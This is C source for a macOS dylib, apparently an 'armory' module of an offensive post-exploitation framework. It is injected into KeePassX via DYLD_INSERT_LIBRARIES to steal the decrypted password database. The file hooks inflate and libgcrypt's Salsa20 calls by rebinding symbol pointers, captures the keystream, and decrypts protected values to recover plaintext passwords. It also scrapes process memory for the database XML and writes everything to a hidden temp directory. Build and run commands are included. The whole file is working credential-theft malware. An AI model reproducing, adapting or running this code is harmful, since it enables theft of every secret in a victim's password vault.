/*
    KeePassX 2.x decrypted database extractor.
    Unlock or open a database then the decrypted XML is written on unlock.

    Loads into the KeePassX process via DYLD_INSERT_LIBRARIES and recovers
    the decrypted KeePass database XML from memory.

    Output files under $KEEPASSX_DUMP_DIR or /private/tmp/.keepassx_dump:
        database_<time>_<n>.xml          Recovered decrypted database XML.
        raw_database_<time>_<n>.xml      Inner XML, protected values intact.
        protected_values_<time>_<n>.txt  Queued Salsa20 plaintexts (hex).
        heap_database_<time>_<n>.xml     Heap scraped <KeePassFile> window.
        dump.log                         Run log.

    Environment overrides:
        KEEPASSX_DUMP_DIR             Output directory.
        KEEPASSX_DUMP_SETTLE_MS       Wait after last inflate output (700).
        KEEPASSX_DUMP_MAX_XML_MB      Capture cap in MiB (64).
        KEEPASSX_DUMP_SCAN_INTERVAL   Heap scan period in seconds (5, 0=off).

    Used against KeePassX 2.0.3 (x86_64) binary. Runs under Rosetta on Apple
    Silicon. KeePassX is unsigned without the hardened runtime, so the loader
    accept DYLD_INSERT_LIBRARIES.

    Build for macOS Intel (x86_64):
        xcrun clang -arch x86_64 -dynamiclib -o keepassx_dump_x86_64.dylib keepassx_dump.c

    Build for macOS Apple Silicon (arm64):
        xcrun clang -arch arm64 -dynamiclib -o keepassx_dump_arm64.dylib keepassx_dump.c

    Build a universal macOS dylib:
        xcrun lipo -create keepassx_dump_x86_64.dylib keepassx_dump_arm64.dylib -output keepassx_dump_universal.dylib

    Run:
        python3 9bites_framework.py run post/actions/injection_dyld_insert_libraries dylib=armory/dylibs/keepassx_dump_universal.dylib binary=/Applications/KeePassX.app/Contents/MacOS/KeePassX
 */

#include <dlfcn.h>
#include <fcntl.h>
#include <mach-o/dyld.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <mach/mach.h>
#include <mach/mach_vm.h>
#include <pthread.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/time.h>
#include <time.h>
#include <unistd.h>
#include <zlib.h>

#define LOG_TAG "[keepassx_dump] "

#define DEFAULT_DUMP_DIR "/private/tmp/.keepassx_dump"
#define XML_ROOT_OPEN "<KeePassFile>"
#define XML_ROOT_CLOSE "</KeePassFile>"
#define XML_PROLOG "<?xml"
/* KeePass2 writers emit protected element values as <Value Protected="True">b64</Value>. */
#define PROT_VALUE_TAG "<Value Protected=\"True\">"
#define PROT_ATTR "Protected=\"True\">"

#define DEFAULT_SETTLE_MS 700
#define DEFAULT_MAX_XML_MB 64
#define DEFAULT_SCAN_INTERVAL_SECS 5

#define SCAN_CHUNK (1U << 20)
#define SCAN_OVERLAP 64U
#define SCAN_REGION_MAX (512UL << 20)
#define SCAN_WINDOW_MAX (32UL << 20)

#define QUEUE_MAX_ITEMS 65536
#define QUEUE_MAX_BYTES (8UL << 20)
#define VALUE_MAX_BYTES (1UL << 20)

/*
 * Salsa20 keystream captured from gcry_cipher_encrypt(handle,..,NULL,0):
 * KeePass2RandomStream::loadBlock() pulls 64-byte blocks this way while the
 * XML reader consumes them strictly in document order.
 */
#define KS_MAX_BYTES (16UL << 20)
static uint8_t *g_ks;
static size_t g_ks_len;
static size_t g_ks_alloc;

/* Detached snapshot used by the reconstruction (worker thread only). */
static uint8_t *g_ks_fin;
static size_t g_ks_fin_len;

#define HANDLES_MAX 256
#define HASH_CACHE 256

/* --------------------------------------------------------------------- */
/* Real library functions                                                 */
/* --------------------------------------------------------------------- */

static int (*real_inflate)(z_streamp, int);
static unsigned int (*real_gcry_cipher_open)(void **, int, int, unsigned int);
static void (*real_gcry_cipher_close)(void *);
static unsigned int (*real_gcry_cipher_decrypt)(void *, void *, size_t,
                                                const void *, size_t);
static unsigned int (*real_gcry_cipher_encrypt)(void *, void *, size_t,
                                                 const void *, size_t);
static int (*real_gcry_map_name)(const char *);
static int g_resolved;     /* 1 partial (no gcrypt), 2 complete */
static int g_salsa_algo;   /* 0 unknown, -1 unavailable, >0 algo id */

/* --------------------------------------------------------------------- */
/* Configuration, logging, file helpers                                   */
/* --------------------------------------------------------------------- */

static pthread_mutex_t g_lock = PTHREAD_MUTEX_INITIALIZER;
static char g_dump_dir[1024];
static int g_log_fd = -1;
static unsigned int g_sequence;
static long g_settle_ms = DEFAULT_SETTLE_MS;
static long g_scan_interval_secs = DEFAULT_SCAN_INTERVAL_SECS;
static size_t g_max_xml_bytes = (size_t)DEFAULT_MAX_XML_MB << 20;

static uint64_t now_ms(void)
{
    struct timeval tv;

    gettimeofday(&tv, NULL);
    return (uint64_t)tv.tv_sec * 1000 + (uint64_t)tv.tv_usec / 1000;
}

static void kd_log(const char *fmt, ...)
{
    char buf[1200];
    int len;
    va_list ap;

    va_start(ap, fmt);
    len = vsnprintf(buf, sizeof(buf) - 1, fmt, ap);
    va_end(ap);
    if (len <= 0)
        return;
    buf[len] = '\n';
    len++;
    (void)write(STDERR_FILENO, buf, (size_t)len);
    if (g_log_fd >= 0)
        (void)write(g_log_fd, buf, (size_t)len);
}

static void dump_path(char *out, size_t out_size, const char *name)
{
    snprintf(out, out_size, "%s/%s", g_dump_dir, name);
}

static int write_file(const char *path, const uint8_t *data, size_t len)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0600);
    size_t off = 0;

    if (fd < 0)
        return -1;
    while (off < len) {
        ssize_t n = write(fd, data + off, len - off);

        if (n <= 0) {
            close(fd);
            return -1;
        }
        off += (size_t)n;
    }
    close(fd);
    return 0;
}

static long env_long(const char *name, long fallback, long min)
{
    const char *value = getenv(name);
    char *end;
    long parsed;

    if (value == NULL || *value == '\0')
        return fallback;
    parsed = strtol(value, &end, 10);
    if (end == value || parsed < min)
        return fallback;
    return parsed;
}

static const uint8_t *find_bytes(const uint8_t *hay, size_t hay_len,
                                 const char *needle, size_t needle_len)
{
    size_t i;

    if (hay == NULL || hay_len < needle_len)
        return NULL;
    for (i = 0; i + needle_len <= hay_len; i++) {
        if (hay[i] == (uint8_t)needle[0] &&
            memcmp(hay + i, needle, needle_len) == 0)
            return hay + i;
    }
    return NULL;
}

static int b64_index(char c)
{
    if (c >= 'A' && c <= 'Z')
        return c - 'A';
    if (c >= 'a' && c <= 'z')
        return c - 'a' + 26;
    if (c >= '0' && c <= '9')
        return c - '0' + 52;
    if (c == '+')
        return 62;
    if (c == '/')
        return 63;
    return -1;
}

/* Decodes standard base64 (padding allowed); returns bytes written. */
static size_t base64_decode(const uint8_t *in, size_t in_len, uint8_t *out,
                            size_t out_size)
{
    uint32_t acc = 0;
    int bits = 0;
    size_t o = 0;
    size_t i;

    for (i = 0; i < in_len && o < out_size; i++) {
        int v = b64_index((char)in[i]);

        if (v < 0)
            break;
        acc = (acc << 6) | (uint32_t)v;
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            out[o++] = (uint8_t)(acc >> bits);
        }
    }
    return o;
}

static size_t count_pattern(const uint8_t *data, size_t len,
                            const char *pattern, size_t pattern_len)
{
    const uint8_t *p = data;
    size_t remaining = len;
    size_t count = 0;

    for (;;) {
        const uint8_t *hit = find_bytes(p, remaining, pattern, pattern_len);

        if (hit == NULL)
            break;
        count++;
        remaining -= (size_t)(hit - p) + pattern_len;
        p = hit + pattern_len;
    }
    return count;
}

/* --------------------------------------------------------------------- */
/* Salsa20 handle tracking and protected-value queue                     */
/* --------------------------------------------------------------------- */

static void *g_salsa_handles[HANDLES_MAX];
static int g_salsa_handle_count;

struct qitem {
    uint8_t *data;
    size_t len;
    struct qitem *next;
};

static struct qitem *g_queue_head;
static struct qitem *g_queue_tail;
static size_t g_queue_items;
static size_t g_queue_bytes;

static void queue_clear(struct qitem **head_out)
{
    struct qitem *item = g_queue_head;

    if (head_out != NULL) {
        *head_out = g_queue_head;
    } else {
        while (item != NULL) {
            struct qitem *next = item->next;

            free(item->data);
            free(item);
            item = next;
        }
    }
    g_queue_head = NULL;
    g_queue_tail = NULL;
    g_queue_items = 0;
    g_queue_bytes = 0;
}

static void queue_push(const uint8_t *data, size_t len)
{
    struct qitem *item;
    uint8_t *copy;

    if (len == 0 || len > VALUE_MAX_BYTES)
        return;
    if (g_queue_items >= QUEUE_MAX_ITEMS ||
        g_queue_bytes + len > QUEUE_MAX_BYTES)
        return;
    copy = (uint8_t *)malloc(len);
    if (copy == NULL)
        return;
    memcpy(copy, data, len);
    item = (struct qitem *)calloc(1, sizeof(*item));
    if (item == NULL) {
        free(copy);
        return;
    }
    item->data = copy;
    item->len = len;
    if (g_queue_tail != NULL)
        g_queue_tail->next = item;
    else
        g_queue_head = item;
    g_queue_tail = item;
    g_queue_items++;
    g_queue_bytes += len;
}

static void salsa_track(void *handle)
{
    if (handle == NULL)
        return;
    if (g_salsa_handle_count < HANDLES_MAX)
        g_salsa_handles[g_salsa_handle_count++] = handle;
}

static void salsa_untrack(void *handle)
{
    int i;

    for (i = 0; i < g_salsa_handle_count; i++) {
        if (g_salsa_handles[i] == handle) {
            g_salsa_handles[i] = g_salsa_handles[--g_salsa_handle_count];
            return;
        }
    }
}

static int salsa_tracked(void *handle)
{
    int i;

    if (handle == NULL)
        return 0;
    for (i = 0; i < g_salsa_handle_count; i++)
        if (g_salsa_handles[i] == handle)
            return 1;
    return 0;
}

/* --------------------------------------------------------------------- */
/* Inner-XML capture (inflate tail)                                       */
/* --------------------------------------------------------------------- */

static uint8_t *g_xml;
static size_t g_xml_len;
static size_t g_xml_alloc;
static int g_capture_active;    /* a database open is in progress */
static int g_capture_complete; /* closing tag was observed */
static uint64_t g_capture_last_ms;

static void capture_start(void)
{
    /* A fresh database read: discard anything left from a stale or failed
     * open and reset the protected-value queue and keystream with it. */
    queue_clear(NULL);
    g_ks_len = 0;
    g_xml_len = 0;
    g_capture_active = 1;
    g_capture_complete = 0;
}

/* Captures Salsa20 keystream material (reader path: in == NULL). */
static void ks_capture(const uint8_t *data, size_t len)
{
    if (len == 0 || len > KS_MAX_BYTES || g_ks_len > KS_MAX_BYTES)
        return;
    if (g_ks_len + len > KS_MAX_BYTES)
        return;
    if (g_ks_alloc - g_ks_len < len) {
        size_t want = g_ks_len + len;
        size_t alloc = g_ks_alloc ? g_ks_alloc : 4096;
        uint8_t *grown;

        while (alloc < want)
            alloc *= 2;
        grown = (uint8_t *)realloc(g_ks, alloc);
        if (grown == NULL)
            return;
        g_ks = grown;
        g_ks_alloc = alloc;
    }
    memcpy(g_ks + g_ks_len, data, len);
    g_ks_len += len;
}

static void append_capture(const uint8_t *data, size_t len)
{
    static const char close_tag[] = XML_ROOT_CLOSE;

    if (len == 0)
        return;
    pthread_mutex_lock(&g_lock);
    if (!g_capture_active)
        capture_start();
    if (g_capture_complete || g_xml_len > g_max_xml_bytes ||
        len > g_max_xml_bytes) {
        pthread_mutex_unlock(&g_lock);
        return;
    }
    if (g_xml_alloc - g_xml_len < len) {
        size_t want = g_xml_len + len;
        size_t alloc = g_xml_alloc ? g_xml_alloc : 65536;
        uint8_t *grown;

        while (alloc < want)
            alloc *= 2;
        grown = (uint8_t *)realloc(g_xml, alloc);
        if (grown == NULL) {
            pthread_mutex_unlock(&g_lock);
            return;
        }
        g_xml = grown;
        g_xml_alloc = alloc;
    }
    memcpy(g_xml + g_xml_len, data, len);
    g_xml_len += len;
    g_capture_last_ms = now_ms();

    /* The closing tag may straddle the previous and the new data. */
    {
        size_t overlap = sizeof(close_tag) - 1;
        size_t scan_from =
            g_xml_len > len + overlap ? g_xml_len - len - overlap : 0;

        if (find_bytes(g_xml + scan_from, g_xml_len - scan_from, close_tag,
                       overlap) != NULL)
            g_capture_complete = 1;
    }
    pthread_mutex_unlock(&g_lock);
}

static void resolve_salsa_algo(void)
{
    static const char *names[] = { "SALSA20", "Salsa20", "salsa20", NULL };
    int i;

    if (g_salsa_algo > 0 || g_salsa_algo == -1)
        return;
    if (real_gcry_map_name == NULL) {
        /* gcrypt not loaded yet (runtime dlopen); retry on the next
         * gcry_cipher_open. */
        return;
    }
    for (i = 0; names[i] != NULL; i++) {
        int algo = real_gcry_map_name(names[i]);

        if (algo > 0) {
            g_salsa_algo = algo;
            kd_log("salsa20 algorithm id %d (gcry_cipher_map_name(\"%s\"))",
                   algo, names[i]);
            return;
        }
    }
    g_salsa_algo = -1;
    kd_log("salsa20 algorithm not known to libgcrypt; protected-value "
           "capture inactive");
}

/* --------------------------------------------------------------------- */
/* Reconstruction of the decrypted XML                                    */
/* --------------------------------------------------------------------- */

static size_t queue_escaped_size(struct qitem *queue)
{
    struct qitem *item;
    size_t total = 0;

    for (item = queue; item != NULL; item = item->next) {
        size_t i;

        for (i = 0; i < item->len; i++)
            if (item->data[i] == '&')
                total += 5; /* &amp; */
            else if (item->data[i] == '<' || item->data[i] == '>')
                total += 4; /* &lt; / &gt; */
            else
                total += 1;
    }
    return total;
}

static void append_escaped(const uint8_t *data, size_t len, char **out_p,
                           size_t *rem_p)
{
    size_t i;
    char *out = *out_p;
    size_t rem = *rem_p;

    for (i = 0; i < len && rem > 0; i++) {
        if (data[i] == '&' && rem >= 5) {
            memcpy(out, "&amp;", 5);
            out += 5;
            rem -= 5;
        } else if (data[i] == '<' && rem >= 4) {
            memcpy(out, "&lt;", 4);
            out += 4;
            rem -= 4;
        } else if (data[i] == '>' && rem >= 4) {
            memcpy(out, "&gt;", 4);
            out += 4;
            rem -= 4;
        } else {
            *out++ = (char)data[i];
            rem--;
        }
    }
    *out_p = out;
    *rem_p = rem;
}

/*
 * Replaces the element text of every protected <Value>: when the reader's
 * Salsa20 keystream was captured, plaintext = base64(text) XOR keystream
 * (values and keystream both follow document order); otherwise the queued
 * gcry_cipher_decrypt plaintexts substitute in queue order. Returns a
 * malloc'd document.
 */
static uint8_t *rebuild_decrypted_xml(const uint8_t *xml, size_t len,
                                      struct qitem *queue, size_t *out_len,
                                      size_t *out_via_keystream)
{
    size_t pattern_count = count_pattern(xml, len, PROT_VALUE_TAG,
                                          sizeof(PROT_VALUE_TAG) - 1);
    const char *pattern = PROT_VALUE_TAG;
    size_t pattern_len = sizeof(PROT_VALUE_TAG) - 1;
    uint8_t *out;
    char *op;
    size_t orem;
    const uint8_t *cursor = xml;
    size_t cursor_len = len;
    struct qitem *next_value = queue;
    size_t via_keystream = 0;
    size_t ks_off = 0;
    size_t ks_worst = g_ks_fin_len * 5 + 64; /* worst-case &amp; escapes */
    uint8_t *cipher;

    *out_via_keystream = 0;
    if (pattern_count == 0) {
        /* Attribute-order fallback for other writer variants. */
        pattern = PROT_ATTR;
        pattern_len = sizeof(PROT_ATTR) - 1;
    }

    out = (uint8_t *)malloc(len + queue_escaped_size(queue) + ks_worst + 64);
    if (out == NULL)
        return NULL;
    cipher = (uint8_t *)malloc(VALUE_MAX_BYTES);
    if (cipher == NULL) {
        free(out);
        return NULL;
    }
    op = (char *)out;
    orem = len + queue_escaped_size(queue) + ks_worst + 64;

    while (cursor_len >= pattern_len) {
        const uint8_t *hit = find_bytes(cursor, cursor_len, pattern,
                                        pattern_len);
        size_t head;
        const uint8_t *end;

        if (hit == NULL)
            break;
        /* Copy up to and including the '>' of the opening element. */
        head = (size_t)(hit - cursor) + pattern_len;
        if (head > orem)
            head = orem;
        memcpy(op, cursor, head);
        op += head;
        orem -= head;
        cursor += head;
        cursor_len -= head;

        /* Element text runs until the next '<'. */
        for (end = cursor; end < xml + len && *end != '<'; end++)
            ;
        {
            size_t text_len = (size_t)(end - cursor);
            size_t ks_left = g_ks_fin_len - ks_off;
            size_t cipher_cap = text_len / 4 * 3 + 3;
            size_t cipher_len = 0;

            if (cipher_cap > VALUE_MAX_BYTES)
                cipher_cap = VALUE_MAX_BYTES;
            if (text_len > 0)
                cipher_len = base64_decode(cursor, text_len, cipher,
                                           cipher_cap);
            if (cipher_len > 0 && ks_left >= cipher_len) {
                /* Reader path: plaintext = base64(text) XOR keystream. */
                size_t i;

                for (i = 0; i < cipher_len; i++)
                    cipher[i] ^= g_ks_fin[ks_off + i];
                ks_off += cipher_len;
                append_escaped(cipher, cipher_len, &op, &orem);
                via_keystream++;
            } else if (next_value != NULL) {
                append_escaped(next_value->data, next_value->len, &op, &orem);
                next_value = next_value->next;
            } else if (text_len > orem) {
                if (orem > 0) {
                    memcpy(op, cursor, orem);
                    op += orem;
                    orem = 0;
                }
            } else {
                memcpy(op, cursor, text_len);
                op += text_len;
                orem -= text_len;
            }
        }
        cursor = end;
        cursor_len = len - (size_t)(cursor - xml);
    }
    if (cursor_len > 0 && orem > 0) {
        size_t tail = cursor_len < orem ? cursor_len : orem;

        memcpy(op, cursor, tail);
        op += tail;
    }
    *out_len = (size_t)(op - (char *)out);
    *out_via_keystream = via_keystream;
    free(cipher);
    return out;
}

static void dump_capture(uint8_t *xml, size_t len, struct qitem *queue,
                         size_t queue_items, int complete)
{
    uint64_t stamp = now_ms();
    unsigned int seq = ++g_sequence;
    char path[1200];
    char name[128];
    uint8_t *rebuilt = NULL;
    size_t rebuilt_len = 0;
    size_t via_keystream = 0;
    size_t protected_count = count_pattern(xml, len, PROT_VALUE_TAG,
                                           sizeof(PROT_VALUE_TAG) - 1);

    if (protected_count == 0)
        protected_count = count_pattern(xml, len, PROT_ATTR,
                                         sizeof(PROT_ATTR) - 1);

    snprintf(name, sizeof(name), "raw_database_%llu_%u.xml",
             (unsigned long long)stamp, seq);
    dump_path(path, sizeof(path), name);
    if (write_file(path, xml, len) == 0)
        kd_log("wrote %s (%zu bytes)", name, len);
    else
        kd_log("failed to write %s", name);

    if (queue_items > 0) {
        char label[128];

        snprintf(label, sizeof(label), "protected_values_%llu_%u.txt",
                 (unsigned long long)stamp, seq);
        dump_path(path, sizeof(path), label);
        {
            FILE *f = fopen(path, "w");
            struct qitem *item;
            size_t idx = 0;

            if (f != NULL) {
                for (item = queue; item != NULL; item = item->next) {
                    size_t i;

                    fprintf(f, "#%zu len=%zu\n", idx++, item->len);
                    for (i = 0; i < item->len; i++)
                        fprintf(f, "%02x", item->data[i]);
                    fprintf(f, "\n\n");
                }
                fclose(f);
                kd_log("wrote %s (%zu plaintext(s))", label, queue_items);
            }
        }
    }

    snprintf(name, sizeof(name), "database_%llu_%u.xml",
             (unsigned long long)stamp, seq);
    dump_path(path, sizeof(path), name);
    rebuilt = rebuild_decrypted_xml(xml, len, queue, &rebuilt_len,
                                    &via_keystream);
    if (rebuilt != NULL) {
        if (write_file(path, rebuilt, rebuilt_len) == 0)
            kd_log("wrote %s (%zu bytes, %zu/%zu protected value(s) "
                   "decrypted)",
                   name, rebuilt_len, via_keystream, protected_count);
        else
            kd_log("failed to write %s", name);
        free(rebuilt);
    } else if (write_file(path, xml, len) == 0) {
        kd_log("wrote %s (raw copy; rebuild failed)", name);
    } else {
        kd_log("failed to write %s", name);
    }

    if (!complete)
        kd_log("warning: closing tag not observed; capture may be truncated");
    if (via_keystream < protected_count && queue_items == 0)
        kd_log("note: %zu protected value(s) in XML, %zu decrypted via "
               "captured keystream (%zu keystream bytes available)",
               protected_count, via_keystream, g_ks_fin_len);
    if (queue_items > 0 && via_keystream < protected_count)
        kd_log("note: %zu protected value(s) in XML, %zu decrypted via "
               "keystream, %zu plaintext(s) substituted in parse order",
               protected_count, via_keystream, queue_items);
}

/* Consumes a settled capture (worker thread). */
static void finalize_capture(void)
{
    uint8_t *xml;
    size_t len;
    struct qitem *queue;
    size_t items;
    int complete;
    uint64_t age;

    pthread_mutex_lock(&g_lock);
    if (!g_capture_active || g_xml_len == 0) {
        pthread_mutex_unlock(&g_lock);
        return;
    }
    age = now_ms() - g_capture_last_ms;
    if (g_capture_complete && age < (uint64_t)g_settle_ms) {
        pthread_mutex_unlock(&g_lock);
        return;
    }
    /* Incomplete captures are only flushed once clearly stalled. */
    if (!g_capture_complete && age < (uint64_t)g_settle_ms * 4) {
        pthread_mutex_unlock(&g_lock);
        return;
    }
    xml = (uint8_t *)malloc(g_xml_len);
    if (xml == NULL) {
        pthread_mutex_unlock(&g_lock);
        return;
    }
    memcpy(xml, g_xml, g_xml_len);
    len = g_xml_len;
    complete = g_capture_complete;
    queue = g_queue_head;
    items = g_queue_items;
    g_queue_head = NULL;
    g_queue_tail = NULL;
    g_queue_items = 0;
    g_queue_bytes = 0;
    if (g_ks_len > 0) {
        g_ks_fin = (uint8_t *)realloc(g_ks_fin, g_ks_len);
        if (g_ks_fin != NULL)
            memcpy(g_ks_fin, g_ks, g_ks_len);
        g_ks_fin_len = g_ks_fin != NULL ? g_ks_len : 0;
    } else {
        g_ks_fin_len = 0;
    }
    g_ks_len = 0;
    g_capture_active = 0;
    g_capture_complete = 0;
    g_xml_len = 0;
    pthread_mutex_unlock(&g_lock);

    dump_capture(xml, len, queue, items, complete);

    free(xml);
    g_ks_fin_len = 0;
    while (queue != NULL) {
        struct qitem *next = queue->next;

        free(queue->data);
        free(queue);
        queue = next;
    }
}

/* --------------------------------------------------------------------- */
/* Fallback: heap scanner                                                 */
/* --------------------------------------------------------------------- */

static uint64_t g_seen_hashes[HASH_CACHE];
static int g_seen_count;

static uint64_t fnv1a(const uint8_t *data, size_t len)
{
    uint64_t hash = 1469598103934665603ULL;
    size_t i;

    for (i = 0; i < len; i++) {
        hash ^= data[i];
        hash *= 1099511628211ULL;
    }
    return hash;
}

static int hash_seen(uint64_t hash)
{
    int i;

    for (i = 0; i < g_seen_count; i++)
        if (g_seen_hashes[i] == hash)
            return 1;
    if (g_seen_count < HASH_CACHE) {
        g_seen_hashes[g_seen_count++] = hash;
    } else {
        g_seen_count = 1;
        g_seen_hashes[0] = hash;
    }
    return 0;
}

static void scan_buffer(const uint8_t *buf, size_t buf_len, uint64_t stamp)
{
    static const char open_tag[] = XML_ROOT_OPEN;
    static const char close_tag[] = XML_ROOT_CLOSE;
    static const char prolog[] = XML_PROLOG;
    size_t from = 0;

    for (;;) {
        const uint8_t *hit;
        const uint8_t *start;
        const uint8_t *window_end;
        size_t window_len;
        uint64_t hash;
        char name[128];
        char path[1200];

        hit = find_bytes(buf + from, buf_len - from, open_tag,
                         sizeof(open_tag) - 1);
        if (hit == NULL)
            return;

        /* Prefer an XML prolog found shortly before the root element. */
        start = hit;
        if ((size_t)(hit - buf) >= sizeof(prolog) - 1) {
            size_t back = (size_t)(hit - buf) < 1024
                              ? (size_t)(hit - buf)
                              : 1024;
            const uint8_t *p;

            for (p = hit - 1; p + 1 > buf + (back >= sizeof(prolog)
                                                ? back - sizeof(prolog) + 1
                                                : 0); p--) {
                if (memcmp(p, prolog, sizeof(prolog) - 1) == 0) {
                    start = p;
                    break;
                }
            }
        }

        window_end = buf + buf_len;
        {
            const uint8_t *close = find_bytes(hit, (size_t)(window_end - hit),
                                              close_tag,
                                              sizeof(close_tag) - 1);

            if (close != NULL)
                window_end = close + sizeof(close_tag) - 1;
        }
        window_len = (size_t)(window_end - start);

        if (window_len > 0 && window_len <= SCAN_WINDOW_MAX) {
            hash = fnv1a(start, window_len);
            if (!hash_seen(hash)) {
                snprintf(name, sizeof(name), "heap_database_%llu_%u.xml",
                         (unsigned long long)stamp, ++g_sequence);
                dump_path(path, sizeof(path), name);
                if (write_file(path, start, window_len) == 0)
                    kd_log("heap scan: wrote %s (%zu bytes)", name,
                           window_len);
                else
                    kd_log("heap scan: failed to write %s", name);
            }
        }

        from = (size_t)(window_end - buf);
        if (from >= buf_len)
            return;
        if (window_len == 0)
            from = (size_t)(hit - buf) + (sizeof(open_tag) - 1);
    }
}

static void heap_scan(uint64_t stamp)
{
    mach_vm_address_t address = 0;
    mach_vm_size_t size;
    vm_region_basic_info_data_64_t info;
    mach_msg_type_number_t info_count = VM_REGION_BASIC_INFO_COUNT_64;
    memory_object_t object;
    uint8_t *chunk;

    chunk = (uint8_t *)malloc(SCAN_CHUNK);
    if (chunk == NULL)
        return;

    while (mach_vm_region(mach_task_self(), &address, &size,
                          VM_REGION_BASIC_INFO_64,
                          (vm_region_info_t)&info, &info_count,
                          &object) == KERN_SUCCESS) {
        mach_vm_address_t lo = address;
        mach_vm_address_t hi = address + size;

        if (size <= SCAN_REGION_MAX &&
            (info.protection & VM_PROT_READ) != 0 &&
            (info.protection & VM_PROT_WRITE) != 0 &&
            info.shared == 0) {
            mach_vm_address_t off;

            for (off = lo; off < hi;) {
                mach_vm_size_t want = SCAN_CHUNK;
                mach_vm_size_t got = 0;

                if (hi - off < want)
                    want = hi - off;
                if (mach_vm_read_overwrite(mach_task_self(), off, want,
                                           (mach_vm_address_t)(uintptr_t)chunk,
                                           &got) == KERN_SUCCESS &&
                    got > SCAN_OVERLAP) {
                    scan_buffer(chunk, (size_t)got, stamp);
                    off += got - SCAN_OVERLAP;
                } else {
                    /* Skip the problem child entirely. */
                    if (got >= want)
                        off += got;
                    else
                        off = hi;
                }
            }
        }
        info_count = VM_REGION_BASIC_INFO_COUNT_64;
        address += size;
    }
    free(chunk);
}

/* --------------------------------------------------------------------- */
/* Background worker                                                      */
/* --------------------------------------------------------------------- */

static void *worker_main(void *unused)
{
    uint64_t next_scan = 0;

    (void)unused;
    for (;;) {
        struct timespec ts;

        finalize_capture();
        if (g_scan_interval_secs > 0) {
            uint64_t now = now_ms();

            if ((int64_t)(now - next_scan) >= 0) {
                heap_scan(now);
                next_scan = now + (uint64_t)g_scan_interval_secs * 1000;
            }
        }
        ts.tv_sec = 0;
        ts.tv_nsec = 10000000L; /* 10 ms settle poll */
        nanosleep(&ts, NULL);
    }
    return NULL;
}

/* --------------------------------------------------------------------- */
/* Lazy-symbol-pointer rebinding (main executable only)                   */
/* --------------------------------------------------------------------- */

static int page_writable(uintptr_t address)
{
    mach_vm_address_t region_address = address;
    mach_vm_size_t region_size;
    vm_region_basic_info_data_64_t info;
    mach_msg_type_number_t info_count = VM_REGION_BASIC_INFO_COUNT_64;
    memory_object_t object;
    kern_return_t kr;

    kr = mach_vm_region(mach_task_self(), &region_address, &region_size,
                        VM_REGION_BASIC_INFO_64,
                        (vm_region_info_t)&info, &info_count, &object);
    if (kr != KERN_SUCCESS)
        return 0;
    if (region_address > address ||
        region_address + region_size < address + sizeof(void *))
        return 0;
    return (info.protection & VM_PROT_WRITE) != 0;
}

struct rebind_target {
    const char *name; /* without the leading underscore */
    void *replacement;
};

static int rebind_image(const struct mach_header_64 *header, intptr_t slide,
                        const struct rebind_target *targets, size_t ntargets)
{
    struct load_command *lc;
    struct symtab_command *symtab_cmd = NULL;
    struct dysymtab_command *dysymtab_cmd = NULL;
    struct segment_command_64 *linkedit = NULL;
    uintptr_t linkedit_base;
    uint32_t i;
    int rebound = 0;

    lc = (struct load_command *)((char *)header + sizeof(*header));
    for (i = 0; i < header->ncmds; i++) {
        if (lc->cmd == LC_SEGMENT_64) {
            struct segment_command_64 *segment =
                (struct segment_command_64 *)lc;

            if (strcmp(segment->segname, SEG_LINKEDIT) == 0)
                linkedit = segment;
        } else if (lc->cmd == LC_SYMTAB) {
            symtab_cmd = (struct symtab_command *)lc;
        } else if (lc->cmd == LC_DYSYMTAB) {
            dysymtab_cmd = (struct dysymtab_command *)lc;
        }
        lc = (struct load_command *)((char *)lc + lc->cmdsize);
    }
    if (linkedit == NULL || symtab_cmd == NULL || dysymtab_cmd == NULL)
        return 0;
    linkedit_base = (uintptr_t)slide + linkedit->vmaddr - linkedit->fileoff;

    lc = (struct load_command *)((char *)header + sizeof(*header));
    for (i = 0; i < header->ncmds; i++) {
        if (lc->cmd == LC_SEGMENT_64) {
            struct segment_command_64 *segment =
                (struct segment_command_64 *)lc;
            uint32_t j;

            for (j = 0; j < segment->nsects; j++) {
                struct section_64 *section = (struct section_64 *)
                    ((char *)segment + sizeof(*segment)) + j;
                uint32_t *indirect;
                uint32_t count;
                uint32_t k;

                if ((section->flags & SECTION_TYPE) !=
                        S_LAZY_SYMBOL_POINTERS ||
                    section->size == 0)
                    continue;
                if (!page_writable((uintptr_t)section->addr +
                                   (uintptr_t)slide))
                    continue;
                indirect = (uint32_t *)(linkedit_base +
                                        dysymtab_cmd->indirectsymoff);
                if (indirect == NULL)
                    continue;
                count = (uint32_t)(section->size / sizeof(void *));
                for (k = 0; k < count; k++) {
                    uint32_t symtab_index =
                        indirect[section->reserved1 + k];
                    struct nlist_64 *symbol;
                    const char *symbol_name;
                    size_t t;

                    if ((symtab_index & (INDIRECT_SYMBOL_LOCAL |
                                          INDIRECT_SYMBOL_ABS)) != 0 ||
                        symtab_index >= symtab_cmd->nsyms)
                        continue;
                    symbol = (struct nlist_64 *)(linkedit_base +
                                symtab_cmd->symoff +
                                (size_t)symtab_index *
                                    sizeof(struct nlist_64));
                    if (symbol->n_un.n_strx == 0)
                        continue;
                    symbol_name = (const char *)(linkedit_base +
                                    symtab_cmd->stroff +
                                    symbol->n_un.n_strx);
                    if (symbol_name[0] != '_')
                        continue;
                    for (t = 0; t < ntargets; t++) {
                        if (strcmp(symbol_name + 1,
                                   targets[t].name) == 0) {
                            void **slot = (void **)((uintptr_t) \
                                          section->addr + (uintptr_t)slide +
                                          (size_t)k * sizeof(void *));

                            *slot = targets[t].replacement;
                            rebound++;
                        }
                    }
                }
            }
        }
        lc = (struct load_command *)((char *)lc + lc->cmdsize);
    }
    return rebound;
}

static void rebind_main_executable(const struct rebind_target *targets,
                                   size_t ntargets)
{
    uint32_t i;

    for (i = 0; i < _dyld_image_count(); i++) {
        const struct mach_header *header = _dyld_get_image_header(i);

        if (header != NULL && header->magic == MH_MAGIC_64 &&
            header->filetype == MH_EXECUTE) {
            int rebound = rebind_image(
                (const struct mach_header_64 *)header,
                _dyld_get_image_vmaddr_slide(i), targets, ntargets);

            kd_log("rebound %d lazy pointer(s) in %s", rebound,
                   _dyld_get_image_name(i) != NULL
                       ? _dyld_get_image_name(i)
                       : "main executable");
            return;
        }
    }
    kd_log("main executable image not found; hooks inactive");
}

/* --------------------------------------------------------------------- */
